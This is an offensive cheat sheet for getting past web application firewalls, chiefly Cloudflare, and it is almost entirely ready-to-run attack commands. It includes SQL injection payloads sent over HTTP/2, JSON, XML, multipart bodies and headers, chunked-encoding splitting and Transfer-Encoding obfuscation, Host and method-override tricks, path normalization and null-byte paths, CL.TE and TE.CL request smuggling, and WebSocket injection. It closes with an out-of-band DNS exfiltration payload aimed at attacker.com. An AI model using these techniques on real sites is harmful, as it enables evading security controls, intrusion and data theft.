# Protocol-Level WAF Bypass

## HTTP/2 Bypass

```bash
# Cloudflare supports HTTP/2 — some WAF rules only inspect HTTP/1.1
curl -s --http2 https://target.com/path

# Send POST via HTTP/2
curl -s --http2 -X POST https://target.com/path \
  -H "Content-Type: application/json" \
  -d '{"id": "1 UNION SELECT 1,2,3--"}'

# Use nghttp2 for more control
nghttp -v https://target.com/path
```

## Transfer-Encoding Tricks

```bash
# Chunked encoding to split payload across chunks
POST /path HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded

5
user=
5
admin
1
&
5
pass=
5
admin
0

# Obfuscate Transfer-Encoding header
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding: chunked, identity
Transfer-Encoding : chunked
Transfer-Encoding: chunked
 (space before header name)
```

## Content-Type Confusion

```bash
# JSON body (some WAFs don't inspect JSON)
curl -s -X POST https://target.com/path \
  -H "Content-Type: application/json" \
  -d '{"username": "admin\" OR \"1\"=\"1", "password": "test"}'

# Multipart form-data
curl -s -X POST https://target.com/path \
  -F "id=1 UNION SELECT 1,2,3--" \
  -F "name=test"

# XML body
curl -s -X POST https://target.com/path \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><id>1 UNION SELECT 1,2,3--</id></root>'
```

## Header Injection

```bash
# Some WAFs don't inspect custom headers
curl -s https://target.com/path \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "X-Real-IP: 127.0.0.1" \
  -H "X-Original-URL: /admin" \
  -H "X-Rewrite-URL: /admin"

# Try SQL injection in headers
curl -s https://target.com/path \
  -H "Referer: ' OR '1'='1" \
  -H "User-Agent: ' OR '1'='1" \
  -H "X-Custom: ' OR '1'='1"
```

## Host Header Manipulation

```bash
# Try different Host header values
curl -s -H "Host: target.com" http://<IP>/path
curl -s -H "Host: target.com:80" http://<IP>/path
curl -s -H "Host: target.com:443" http://<IP>/path
curl -s -H "Host: target.com." http://<IP>/path  # trailing dot

# Try with X-Forwarded-Host
curl -s -H "X-Forwarded-Host: target.com" http://<IP>/path
```

## Connection Header Tricks

```bash
# HTTP/1.1 Connection: keep-alive vs close
# Some WAFs behave differently
curl -s -H "Connection: close" https://target.com/path
curl -s -H "Connection: keep-alive" https://target.com/path
```

## HTTP Method Variation

```bash
# Try different HTTP methods
curl -s -X GET https://target.com/path
curl -s -X POST https://target.com/path
curl -s -X PUT https://target.com/path
curl -s -X DELETE https://target.com/path
curl -s -X PATCH https://target.com/path
curl -s -X OPTIONS https://target.com/path
curl -s -X TRACE https://target.com/path

# Method override headers
curl -s -X GET https://target.com/path \
  -H "X-HTTP-Method-Override: POST"
curl -s -X GET https://target.com/path \
  -H "X-Method-Override: POST"
```

## Path Normalization Tricks

```bash
# Double slashes
//path
///path
//path//to//resource

# Dot segments
/./path
/path/./to/resource
/path/../path/to/resource

# Encoded dots
/%2e/path
/path/%2e/to/resource

# Semicolon in path (Tomcat, Jetty)
/path;jsessionid=xxx/to/resource

# Null byte in path
/path%00.jpg
/path%00.php
```

## Cloudflare-Specific Protocol Bypass

```bash
# Cloudflare Argo Tunnel — if origin uses Argo, direct IP won't work
# Instead, try to find non-Argo endpoints

# Cloudflare Workers — if the app uses Workers, the origin might be different
# Check for cf-worker header

# Cloudflare Page Rules — some paths might have different security levels
# Test: /api/*, /admin/*, /static/*

# Cloudflare Rate Limiting — separate from WAF rules
# Rate limits are per-IP, WAF rules are per-request
# Bypass rate limits with IP rotation, but WAF rules still apply
```

## HTTP Request Smuggling (Cloudflare + Origin)

```bash
# If Cloudflare and origin disagree on request boundaries:

# CL.TE variant
POST /path HTTP/1.1
Host: target.com
Content-Length: 44
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
X: X

# TE.CL variant
POST /path HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0

```

## WebSocket Bypass

```bash
# If the app uses WebSockets, WAF might not inspect WS frames
# Connect via WebSocket and send payloads in WS messages
wscat -c wss://target.com/ws
> {"action": "search", "query": "' OR 1=1--"}
```

## Validation

```bash
# After finding a bypass technique, verify it actually works:
# 1. Payload reaches the origin (not just "not blocked by WAF")
# 2. Payload executes on the origin
# 3. You get the expected output (data, RCE output, etc.)

# Use OOB callback to confirm
curl -s https://target.com/path \
  -d "id=1 UNION SELECT LOAD_FILE(CONCAT('\\\\',VERSION(),'.attacker.com\\share'))--"
# Check attacker.com DNS logs for MySQL version
```
